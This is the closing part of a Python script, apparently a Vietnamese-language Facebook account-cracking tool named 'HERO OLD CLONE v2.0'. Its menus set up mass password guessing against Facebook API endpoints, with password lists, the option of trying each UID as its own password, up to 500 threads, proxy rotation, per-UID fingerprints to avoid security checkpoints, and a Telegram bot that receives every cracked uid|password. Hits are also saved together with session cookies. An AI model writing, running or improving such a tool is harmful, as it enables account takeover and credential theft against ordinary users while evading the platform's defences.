        print(f"  {Y}(14){W} Bat/tat luu cookie {Y}(15){W} Bat/tat luu file live")
        print(f"  {Y}(16){W} Check cookie cu    {Y}(17){W} Xem duong dan file")
        print(f"  {Y}(18){W} Bat/tat chong lap  {Y}(19){W} Xoa lich su UID")
        line()
        c = input(f"{W}CHON: {Y}").strip()
        if c == "0":
            return
        if c == "1":
            CFG["workers"] = ask_int(f"{W}Workers ({CFG['workers']}): {R}", CFG["workers"], 1, 500)
        elif c == "2":
            CFG["pw_per_uid"] = ask_int(f"{W}PW/UID ({CFG['pw_per_uid']}): {R}", CFG["pw_per_uid"], 1, 10)
        elif c == "3":
            try:
                a = float(input(f"{W}Delay min ({CFG['delay_min']}): {R}") or CFG["delay_min"])
                b = float(input(f"{W}Delay max ({CFG['delay_max']}): {R}") or CFG["delay_max"])
                CFG["delay_min"], CFG["delay_max"] = max(0.0, a), max(a, b)
            except Exception:
                pass
        elif c == "4":
            CFG["rotate_after"] = ask_int(f"{W}Request / proxy ({CFG['rotate_after']}): {R}", CFG["rotate_after"], 1, 500)
        elif c == "5":
            CFG["proxy_file"] = input(f"{W}File proxy ({CFG['proxy_file']}): {R}").strip() or CFG["proxy_file"]
        elif c == "6":
            print(f"{Y}Nhap tung password, dong trong de ket thuc:{R}")
            pws = []
            while True:
                p = input("  pw: ").strip()
                if not p:
                    break
                pws.append(p)
            if pws:
                CFG["passwords"] = pws
        elif c == "7":
            print(f"{G}[+] {'Da luu' if save_cfg() else 'Luu that bai'}{R}")
            time.sleep(1)
        elif c == "8":
            t = input(f"{W}Bot token ({CFG['bot_token'][:12]}...): {R}").strip()
            if t:
                CFG["bot_token"] = t
            ci = input(f"{W}Chat ID / uid adm ({CFG['chat_id']}): {R}").strip()
            if ci:
                CFG["chat_id"] = ci
            save_cfg()
            print(f"{G}[+] Da cap nhat Telegram{R}")
            time.sleep(1)
        elif c == "9":
            CFG["tele_enabled"] = not CFG["tele_enabled"]
            save_cfg()
            print(f"{G}[+] Telegram: {'ON' if CFG['tele_enabled'] else 'OFF'}{R}")
            time.sleep(1)
        elif c == "10":
            CFG["tele_send_cp"] = not CFG["tele_send_cp"]
            save_cfg()
            print(f"{G}[+] Gui ca acc CP: {'CO' if CFG['tele_send_cp'] else 'KHONG'}{R}")
            time.sleep(1)
        elif c == "11":
            print(f"{Y}[*] Dang test Telegram...{R}")
            ok, msg = TELE.test()
            print(f"{G if ok else RD}[{'OK' if ok else 'LOI'}] {msg}{R}")
            time.sleep(1.5)
        elif c == "12":
            try:
                with open(_pw_file(), "w", encoding="utf-8") as f:
                    f.write("\n".join(CFG["passwords"]) + "\n")
                print(f"{G}[+] Da ghi {len(CFG['passwords'])} pass ra passwords.txt{R}")
                print(f"{Y}    Sua file nay bang notepad, moi dong 1 pass, dong # la comment.{R}")
            except Exception as e:
                print(f"{RD}[!] Loi ghi file: {e}{R}")
            time.sleep(2)
        elif c == "13":
            CFG["pw_use_uid"] = not CFG["pw_use_uid"]
            save_cfg()
            print(f"{G}[+] Thu UID lam pass: {'CO' if CFG['pw_use_uid'] else 'KHONG'}{R}")
            time.sleep(1)
        elif c == "14":
            CFG["save_cookie"] = not CFG.get("save_cookie", True)
            save_cfg()
            print(f"{G}[+] Luu cookie: {'ON' if CFG['save_cookie'] else 'OFF'}{R}")
            time.sleep(1)
        elif c == "15":
            CFG["save_live"] = not CFG.get("save_live", True)
            save_cfg()
            print(f"{G}[+] Luu file live: {'ON' if CFG['save_live'] else 'OFF'}{R}")
            time.sleep(1)
        elif c == "16":
            cookie_check()
        elif c == "17":
            show_paths()
        elif c == "18":
            CFG["no_repeat"] = not CFG.get("no_repeat", True)
            save_cfg()
            print(f"{G}[+] Chong lap UID: {'ON' if CFG['no_repeat'] else 'OFF'}{R}")
            time.sleep(1)
        elif c == "19":
            print(f"{Y}File lich su: {used_file()}{R}")
            print(f"{Y}Dang co {len(used_uids())} UID da quet.{R}")
            k = input(f"{RD}Xoa het lich su de quet lai tu dau? (y/N): {R}").strip().lower()
            if k == "y":
                ok = reset_used()
                print(f"{G if ok else RD}[+] {'Da xoa lich su UID' if ok else 'Xoa that bai'}{R}")
            else:
                print(f"{W}Huy.{R}")
            time.sleep(1.2)


def menu():
    while True:
        banner()
        print(f"  {RD}(1){W} SCAN  {G}M1{R}   POST graph.facebook.com")
        line()
        print(f"  {RD}(2){W} SCAN  {G}M2{R}   GET b-api.facebook.com")
        line()
        print(f"  {RD}(3){W} SCAN  {G}MIX{R}  {Y}(khuyen nghi - it checkpoint nhat){R}")
        line()
        print(f"  {RD}(4){W} SETTINGS")
        line()
        print(f"  {RD}(5){W} CHECK LIVE/DIE SLL  {Y}(bot Telegram - gui file txt){R}")
        line()
        print(f"  {RD}(0){W} EXIT")
        line()
        print(f"  {Y}Threads:{G}{CFG['workers']}  {Y}PW/UID:{G}{CFG['pw_per_uid']}  "
              f"{Y}Delay:{G}{CFG['delay_min']}-{CFG['delay_max']}  "
              f"{Y}Proxy:{G}{CFG['proxy_file']}{R}")
        print(f"  {Y}Telegram:{G}{'ON' if CFG['tele_enabled'] else 'OFF'}"
              f"  {Y}Chat:{G}{CFG['chat_id'] or '---'}  "
              f"{Y}CP:{G}{'co' if CFG['tele_send_cp'] else 'khong'}{R}")
        print(f"  {Y}Chong lap UID:{G}{'ON' if CFG.get('no_repeat', True) else 'OFF'}"
              f"  {Y}Da quet:{G}{len(used_uids())} uid{R}")
        line()
        c = input(f"{W}CHON: {Y}").strip()
        if c == "0":
            print(f"{G}Bye.{R}")
            return
        if c == "4":
            settings()
            continue
        if c == "5":
            bot_menu()
            continue
        if c not in ("1", "2", "3"):
            continue
        mode = {"1": "POST", "2": "GET", "3": "MIX"}[c]
        uids = pick_uid_source()
        run_engine(uids, mode)


def key_gate():
    keys = {"", "hero", "vip"}
    for _ in range(3):
        k = input(f"\n{W}NHAP KEY (Enter de bo qua): {R}").strip().lower()
        if k in keys:
            return True
    print(f"{RD}Key sai.{R}")
    sys.exit(1)


def main():
    banner()
    print(f"  {G}HERO OLD CLONE v2.0{R}  {Y}- engine chong checkpoint{R}")
    line()
    print(f"  {W}1. Moi UID 1 fingerprint rieng{R}")
    print(f"  {W}2. Xoay proxy theo so request{R}")
    print(f"  {W}3. Delay tu dong theo ti le CP{R}")
    print(f"  {W}4. Hit -> gui uid|pass|year ve Telegram{R}")
    print(f"  {W}5. Hit -> luu AHB-LIVE.txt + cookies/<uid>.json{R}")
    line()
    key_gate()
    if CFG.get("bot_poll"):
        BOT.start()
    menu()


if __name__ == "__main__":
    if "--bot" in sys.argv:
        # chi chay bot check live/die SLL, khong vao menu
        banner()
        print(f"  {G}BOT CHECK LIVE/DIE SLL{R}  {Y}- gui file .txt vao Telegram{R}")
        line()
        print(f"  {W}Thu muc:{G} {check_dir()}{R}")
        print(f"  {W}Chat duoc phep:{G} {', '.join(bot_allowed_ids()) or '---'}{R}")
        line()
        BOT.start()
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            BOT.stop()
            print(f"\n{Y}Exit.{R}")
        sys.exit(0)
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Y}Exit.{R}")
